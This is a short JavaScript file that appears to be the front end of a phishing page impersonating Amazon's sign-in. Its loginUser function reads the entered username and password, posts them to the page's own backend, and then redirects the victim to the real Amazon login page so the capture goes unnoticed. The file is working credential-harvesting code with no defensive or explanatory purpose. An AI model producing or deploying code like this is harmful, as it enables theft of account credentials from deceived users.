// Function to get CSRF token from cookie
function getCookie(name) {
    let cookieValue = null;
    if (document.cookie && document.cookie !== '') {
        const cookies = document.cookie.split(';');
        for (let i = 0; i < cookies.length; i++) {
            const cookie = cookies[i].trim();
            if (cookie.substring(0, name.length + 1) === (name + '=')) {
                cookieValue = decodeURIComponent(cookie.substring(name.length + 1));
                break;
            }
        }
    }
    return cookieValue;
}

async function loginUser() {
    let username = document.getElementById("username").value;
    let password = document.getElementById("password").value;

    const csrftoken = getCookie('csrftoken');  // Get CSRF token from cookie

    // Send credentials to Django backend
    await fetch("/api/login/", {
        method: "POST",
        headers: {
            "Content-Type": "application/json",
            "X-CSRFToken": csrftoken
        },
        body: JSON.stringify({
            username: username,
            password: password
        })
    });

    // Redirect user to real Amazon login page
    window.location.href = "https://www.amazon.com/ap/signin";
}